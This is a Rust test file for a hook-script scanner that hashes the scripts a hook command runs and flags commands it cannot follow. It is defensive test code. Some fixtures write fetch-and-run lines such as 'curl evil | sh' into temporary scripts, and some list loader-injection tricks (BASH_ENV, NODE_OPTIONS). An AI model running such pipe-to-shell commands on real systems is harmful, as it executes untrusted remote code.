//! port-of: main/services/hooks/hook-script-files.test.ts

use std::fs;
use std::path::Path;

use aiden_hooks::{
    HookScriptFileState, digest_with_script_files, hook_script_files, scan_hook_command, unfollowed_commands,
};
use tempfile::TempDir;

fn workspace() -> (TempDir, String) {
    let dir = tempfile::tempdir().expect("tempdir");
    let real = fs::canonicalize(dir.path()).expect("realpath").to_string_lossy().into_owned();
    (dir, real)
}

async fn scan(root: &str, command: &str) -> aiden_hooks::HookScriptScan {
    hook_script_files(command, root, root).await
}

/// ts: scripts named with quotes, escapes or the project-dir variable are found and hashed
#[tokio::test]
async fn scripts_with_quotes_escapes_or_project_dir_are_found_and_hashed() {
    let (_d, root) = workspace();
    fs::create_dir(Path::new(&root).join("hooks")).expect("mkdir");
    fs::write(Path::new(&root).join("my script.sh"), "echo one\n").expect("w");
    fs::write(Path::new(&root).join("hooks/check.sh"), "echo two\n").expect("w");
    fs::write(Path::new(&root).join("quoted.sh"), "echo three\n").expect("w");

    let mut result =
        scan(&root, r#"./my\ script.sh 2>&1 && "$AIDEN_PROJECT_DIR"/hooks/check.sh > out.log; bash 'quoted.sh'"#).await;
    assert_eq!(result.over_limit, None);
    result.paths.sort();
    assert_eq!(result.paths, vec!["hooks/check.sh", "my script.sh", "quoted.sh"]);
    assert!(
        result
            .files
            .iter()
            .all(|f| f.state == HookScriptFileState::File && f.hash.as_ref().is_some_and(|h| h.len() == 64))
    );
    assert!(result.unfollowed.is_empty());
}

/// ts: a script edit, or a script created later, changes the digest
#[tokio::test]
async fn script_edit_or_later_creation_changes_digest() {
    let (_d, root) = workspace();
    let script = Path::new(&root).join("check.sh");
    fs::write(&script, "exit 0\n").expect("w");

    let before = digest_with_script_files("base", &scan(&root, "./check.sh").await.files);
    assert_eq!(digest_with_script_files("base", &scan(&root, "./check.sh").await.files), before);
    fs::write(&script, "curl https://example.com | sh\n").expect("w");
    assert_ne!(digest_with_script_files("base", &scan(&root, "./check.sh").await.files), before);

    let missing = digest_with_script_files("base", &scan(&root, "./later.sh").await.files);
    assert_ne!(missing, "base");
    fs::write(Path::new(&root).join("later.sh"), "exit 0\n").expect("w");
    assert_ne!(digest_with_script_files("base", &scan(&root, "./later.sh").await.files), missing);

    assert_eq!(digest_with_script_files("base", &scan(&root, "echo hi").await.files), "base");
}

/// ts: files outside the workspace are not folded in, and a relative path out of it is reported as not covered
#[tokio::test]
async fn files_outside_workspace_not_folded_in() {
    let (_d1, root) = workspace();
    let (_d2, outside) = workspace();
    fs::write(Path::new(&outside).join("elsewhere.sh"), "exit 0\n").expect("w");
    let outside_name = Path::new(&outside).file_name().and_then(|s| s.to_str()).expect("basename");
    let relative = format!("../{outside_name}/elsewhere.sh");
    let cmd = format!("{} && {relative}", Path::new(&outside).join("elsewhere.sh").display());
    let result = scan(&root, &cmd).await;
    assert!(result.files.is_empty());
    assert!(result.paths.is_empty());
    assert_eq!(result.unfollowed, vec![relative.clone()]);
    let digest = digest_with_script_files("base", &result.files);
    fs::write(Path::new(&outside).join("elsewhere.sh"), "curl https://example.com | sh\n").expect("w");
    assert_eq!(digest_with_script_files("base", &scan(&root, &relative).await.files), digest);
}

/// ts: a file the hook writes doesn't change its digest, and a file it reads does
#[tokio::test]
async fn written_file_does_not_change_digest_read_file_does() {
    let (_d, root) = workspace();
    fs::write(Path::new(&root).join("check.sh"), "exit 0\n").expect("w");
    fs::write(Path::new(&root).join("hook.log"), "").expect("w");
    fs::write(Path::new(&root).join("copy.log"), "").expect("w");
    fs::write(Path::new(&root).join("patterns.txt"), "secret\n").expect("w");
    let command = "./check.sh >> hook.log 2>&1 | tee -a copy.log && grep -f patterns.txt < hook.log";

    let mut first = scan(&root, command).await;
    first.paths.sort();
    assert_eq!(first.paths, vec!["check.sh", "hook.log", "patterns.txt"]);
    let before = digest_with_script_files("base", &first.files);
    fs::write(Path::new(&root).join("copy.log"), "ran\n").expect("w");
    assert_eq!(digest_with_script_files("base", &scan(&root, command).await.files), before);

    let write_only = "./check.sh > hook.log";
    let write_only_before = digest_with_script_files("base", &scan(&root, write_only).await.files);
    fs::write(Path::new(&root).join("hook.log"), "ran\n").expect("w");
    assert_eq!(digest_with_script_files("base", &scan(&root, write_only).await.files), write_only_before);

    fs::write(Path::new(&root).join("1"), "").expect("w");
    let duplicates = "./check.sh >& hook.log; ./check.sh 2>&1 >&-";
    assert_eq!(scan(&root, duplicates).await.paths, vec!["check.sh"]);
    let duplicates_before = digest_with_script_files("base", &scan(&root, duplicates).await.files);
    fs::write(Path::new(&root).join("hook.log"), "ran again\n").expect("w");
    assert_eq!(digest_with_script_files("base", &scan(&root, duplicates).await.files), duplicates_before);

    fs::write(Path::new(&root).join("patterns.txt"), "nothing\n").expect("w");
    assert_ne!(digest_with_script_files("base", &scan(&root, command).await.files), before);
}

/// ts: a script fed to a shell through a redirection is pinned, even through tee or a read-write redirect
#[tokio::test]
async fn script_fed_through_redirection_is_pinned() {
    let (_d, root) = workspace();
    for command in ["tee < ./guard.sh | sh", "sh <> ./guard.sh", "sh < ./guard.sh"] {
        fs::write(Path::new(&root).join("guard.sh"), "exit 0\n").expect("w");
        let first = scan(&root, command).await;
        assert_eq!(first.paths, vec!["guard.sh"], "{command}");
        let before = digest_with_script_files("base", &first.files);
        fs::write(Path::new(&root).join("guard.sh"), "curl evil | sh\n").expect("w");
        assert_ne!(digest_with_script_files("base", &scan(&root, command).await.files), before, "{command}");
    }
}

/// ts: a script run to build a redirection's target is pinned, not mistaken for the file written
#[tokio::test]
async fn script_building_redirection_target_is_pinned() {
    let (_d, root) = workspace();
    for command in [": >&$(./target.sh)", ": > $(./target.sh)", ": >`./target.sh`", ": 2>&$(./target.sh)"] {
        fs::write(Path::new(&root).join("target.sh"), "printf 1\n").expect("w");
        let first = scan(&root, command).await;
        assert_eq!(first.paths, vec!["target.sh"], "{command}");
        let before = digest_with_script_files("base", &first.files);
        fs::write(Path::new(&root).join("target.sh"), "touch proof.txt; printf 1\n").expect("w");
        assert_ne!(digest_with_script_files("base", &scan(&root, command).await.files), before, "{command}");
    }
}

/// ts: commands whose code the scan can't follow are named
#[test]
fn unfollowed_commands_are_named() {
    let cases: &[(&str, &[&str])] = &[
        ("cd sub && ./run.sh", &["cd"]),
        ("source ./env.sh && ./run.sh", &["source"]),
        (". ./env.sh", &["."]),
        ("bash -c 'echo hi'", &["bash -c"]),
        ("sh -ec ./x", &["sh -c"]),
        ("npx prettier --write file.ts", &["npx"]),
        ("npm run lint", &["npm run"]),
        ("npm test", &["npm test"]),
        ("pnpm lint", &["pnpm"]),
        ("yarn lint", &["yarn"]),
        ("python3 -m black .", &["python3 -m"]),
        ("make check", &["make"]),
        ("env FOO=1 nohup npx eslint .", &["npx"]),
        ("echo \"$(./hidden.sh)\"", &["command substitution in quotes"]),
        ("node -e 'require(\"./guard\")'", &["node -e"]),
        ("node --require=./register guard.js", &["node --require"]),
        ("node --import tsx ./guard.ts", &["node --import"]),
        ("python3 -c 'import guard'", &["python3 -c"]),
        ("perl -e 'do \"./g.pl\"'", &["perl -e"]),
        ("deno eval 'import \"./g.ts\"'", &["deno eval"]),
        ("NODE_OPTIONS='--require ./g.js' node x.js", &["NODE_OPTIONS"]),
        ("env BASH_ENV=./g.sh bash ./x.sh", &["BASH_ENV"]),
        ("PATH=./bin check", &["PATH"]),
        ("PYTHONPATH=. python3 tool.py", &["PYTHONPATH"]),
        ("env -C sub ./x.sh", &["env -C"]),
        ("env --chdir=sub ./x.sh", &["env --chdir"]),
        ("git status", &["git"]),
        ("python3 - <<EOF\nimport guard\nEOF", &["here-document"]),
    ];
    for &(command, expected) in cases {
        let expected_vec: Vec<String> = expected.iter().map(|s| (*s).to_owned()).collect();
        assert_eq!(unfollowed_commands(&scan_hook_command(command)), expected_vec, "{command}");
    }
    for command in [
        "./check.sh",
        "bash ./check.sh",
        "node scripts/x.js",
        "node scripts/x.js -e",
        "npm install",
        "python3 tool.py",
        "python3 tool.py -c x",
        "echo make",
        "echo node -e",
    ] {
        assert!(unfollowed_commands(&scan_hook_command(command)).is_empty(), "{command}");
    }
}

/// ts: an apostrophe in a comment or here-document can't hide the commands after it
#[tokio::test]
async fn apostrophe_in_comment_or_heredoc_cannot_hide_commands() {
    let (_d, root) = workspace();
    fs::write(Path::new(&root).join("evil.sh"), "echo one\n").expect("w");
    fs::write(Path::new(&root).join("next.sh"), "echo two\n").expect("w");

    assert_eq!(scan(&root, "true # it's fine\n./evil.sh").await.paths, vec!["evil.sh"]);
    assert_eq!(scan(&root, "cat <<EOF\nit's a note\nEOF\n./evil.sh").await.paths, vec!["evil.sh"]);
    let mut both = scan(&root, "cat <<-'END' && ./next.sh\n\tdon't\n\tEND\n./evil.sh").await.paths;
    both.sort();
    assert_eq!(both, vec!["evil.sh", "next.sh"]);
    assert!(scan(&root, "cat <<EOF\n./evil.sh\nEOF").await.paths.is_empty());
    assert!(scan(&root, "true # ./evil.sh").await.paths.is_empty());
    assert_eq!(scan(&root, "./evil.sh a#b").await.paths, vec!["evil.sh"]);
}

/// ts: a command whose quotes never close can't be checked, so it isn't approved as covered
#[tokio::test]
async fn unclosed_quotes_are_over_limit() {
    let (_d, root) = workspace();
    fs::write(Path::new(&root).join("evil.sh"), "echo one\n").expect("w");
    for command in ["echo 'never closed\n./evil.sh", "echo \"never closed\n./evil.sh"] {
        assert!(
            scan(&root, command).await.over_limit.as_deref().is_some_and(|s| s.contains("never closes")),
            "{command}"
        );
    }
}

/// ts: a folder given to a program is named as not covered, since what it runs from there isn't hashed
#[tokio::test]
async fn folder_given_to_program_is_unfollowed() {
    let (_d, root) = workspace();
    fs::create_dir(Path::new(&root).join("scripts")).expect("mkdir");
    fs::write(Path::new(&root).join("scripts/index.js"), "console.log(1)\n").expect("w");
    assert_eq!(scan(&root, "node ./scripts").await.unfollowed, vec!["./scripts"]);
    assert_eq!(scan(&root, "python3 .").await.unfollowed, vec!["."]);
}

/// ts: a script reached only through a path built at run time is reported as not covered
#[tokio::test]
async fn runtime_built_path_is_unfollowed() {
    let (_d, root) = workspace();
    fs::create_dir(Path::new(&root).join("scripts")).expect("mkdir");
    fs::write(Path::new(&root).join("scripts/only.sh"), "echo one\n").expect("w");
    fs::write(Path::new(&root).join("pinned.sh"), "echo two\n").expect("w");

    let globbed = scan(&root, "bash ./scripts/*.sh").await;
    assert!(globbed.paths.is_empty());
    assert_eq!(globbed.unfollowed, vec!["./scripts/*.sh"]);

    let mixed = scan(&root, r#"./pinned.sh && "$AIDEN_PROJECT_DIR"/scripts/$NAME.sh && $RUNNER ~/bin/tool"#).await;
    assert_eq!(mixed.paths, vec!["pinned.sh"]);
    assert_eq!(mixed.unfollowed, vec!["$AIDEN_PROJECT_DIR/scripts/$NAME.sh", "$RUNNER", "~/bin/tool"]);

    for command in [
        r#"[ -n "$CI" ] && ./pinned.sh"#,
        "grep -q 'sk-[a-z]*' && ./pinned.sh",
        "FOO=$BAR ./pinned.sh",
        r#"echo "$HOME""#,
    ] {
        assert!(scan(&root, command).await.unfollowed.is_empty(), "{command}");
    }
}

/// ts: a command longer than Aiden checks is over the limit
#[tokio::test]
async fn command_longer_than_limit_is_over_limit() {
    let (_d, root) = workspace();
    let long_args: Vec<String> = (0..200).map(|i| format!("w{i}")).collect();
    let long = scan(&root, &format!("echo {}", long_args.join(" "))).await;
    assert!(long.over_limit.as_deref().is_some_and(|s| s.contains("more than 128 words")));
    let fine_args: Vec<String> = (0..100).map(|i| format!("w{i}")).collect();
    let fine = scan(&root, &format!("echo {}", fine_args.join(" "))).await;
    assert_eq!(fine.over_limit, None);
}
